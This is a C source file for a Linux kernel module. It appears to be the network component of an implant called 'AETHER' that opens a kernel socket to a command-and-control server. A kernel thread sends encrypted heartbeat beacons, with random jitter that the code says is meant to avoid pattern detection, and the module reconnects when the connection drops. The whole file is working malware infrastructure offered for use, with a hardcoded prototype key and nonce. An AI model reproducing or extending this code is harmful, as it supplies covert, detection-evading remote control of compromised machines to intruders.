#include "network.h"
#include <linux/inet.h>
#include <linux/delay.h>
#include <linux/kthread.h>
#include <net/sock.h>

static struct task_struct *beacon_thread;
static struct sock *server_sk;
static struct socket *server_socket;
static aes_context_t enc_ctx;

// Hardcoded Key and Nonce for prototype
static const uint8_t master_key[AES_KEY_SIZE] = {
    0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07,
    0x08, 0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x0e, 0x0f,
    0x10, 0x11, 0x12, 0x13, 0x14, 0x15, 0x16, 0x17,
    0x18, 0x19, 0x1a, 0x1b, 0x1c, 0x1d, 0x1e, 0x1f
};
static const uint8_t master_nonce[12] = {
    0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07,
    0x08, 0x09, 0x0a, 0x0b
};

/**
 * Thread function that runs periodically to send beacons.
 */
static int beacon_loop(void *arg) {
    while (!kthread_should_stop()) {
        // Jitter: Add random delay between 0-10 seconds to avoid pattern detection
        msleep((get_random_int() % 10000) + 1000);
        
        // Send heartbeat
        send_beacon(PKT_HEARTBEAT, NULL, 0);
        
        // Sleep for the main interval
        msleep(BEACON_INTERVAL_SEC * 1000);
    }
    return 0;
}

/**
 * Helper to create a TCP socket to the C2 server.
 */
static int create_c2_socket(void) {
    int err;
    
    err = sock_create_kern(AF_INET, SOCK_STREAM, IPPROTO_TCP, &server_socket);
    if (err < 0) {
        printk(KERN_ERR "[AETHER] Failed to create socket.\n");
        return err;
    }
    
    server_sk = server_socket->sk;
    
    // Connect to C2
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(C2_SERVER_PORT);
    addr.sin_addr.s_addr = in_aton(C2_SERVER_IP);
    
    err = kernel_connect(server_socket, (struct sockaddr *)&addr, sizeof(addr), MSG_DONTWAIT);
    if (err && err != -EINPROGRESS) {
        printk(KERN_ERR "[AETHER] Connection failed.\n");
        sock_release(server_socket);
        return err;
    }
    
    DPRINTK("Connected to C2 at %s:%d\n", C2_SERVER_IP, C2_SERVER_PORT);
    return 0;
}

/**
 * Sends an encrypted beacon payload.
 */
int send_beacon(packet_type_t type, const char *data, uint32_t len) {
    if (!server_socket || !server_socket->sk) {
        // Reconnect if disconnected
        if (create_c2_socket() != 0) return -1;
    }
    
    beacon_payload_t payload;
    memset(&payload, 0, sizeof(payload));
    payload.timestamp = ktime_get_real_ns();
    payload.type = type;
    payload.data_len = len;
    
    if (data && len > 0) {
        memcpy(payload.data, data, len);
    }
    
    // Encrypt the payload
    uint32_t payload_size = sizeof(beacon_payload_t);
    // Note: In real AES-GCM, the ciphertext might be slightly larger due to tag.
    // We'll assume in-place encryption for this prototype.
    crypto_encrypt(&enc_ctx, (uint8_t*)&payload, &payload_size);
    
    // Send via kernel socket
    struct msghdr msg;
    struct kvec iov;
    memset(&msg, 0, sizeof(msg));
    iov.iov_base = &payload;
    iov.iov_len = payload_size;
    
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    
    int sent = kernel_sendmsg(server_socket, &msg, &iov, 1, payload_size);
    
    if (sent < 0) {
        printk(KERN_ERR "[AETHER] Send failed: %d\n", sent);
        sock_release(server_socket);
        create_c2_socket(); // Try to reconnect
    } else {
        DPRINTK("Beacon sent: Type %d, Size %d\n", type, sent);
    }
    
    return sent;
}

int network_init(void) {
    // Initialize crypto context
    crypto_init(&enc_ctx, master_key, master_nonce);
    
    // Create C2 connection
    if (create_c2_socket() != 0) {
        printk(KERN_ERR "[AETHER] Initial connection failed.\n");
        return -1;
    }
    
    // Start beacon thread
    beacon_thread = kthread_run(beacon_loop, NULL, "aether_beacon");
    if (IS_ERR(beacon_thread)) {
        printk(KERN_ERR "[AETHER] Failed to start beacon thread.\n");
        return -1;
    }
    
    DPRINTK("Network layer active. Beaconing started.\n");
    return 0;
}

void network_cleanup(void) {
    if (beacon_thread) {
        kthread_stop(beacon_thread);
    }
    if (server_socket) {
        sock_release(server_socket);
    }
    DPRINTK("Network layer stopped.\n");
}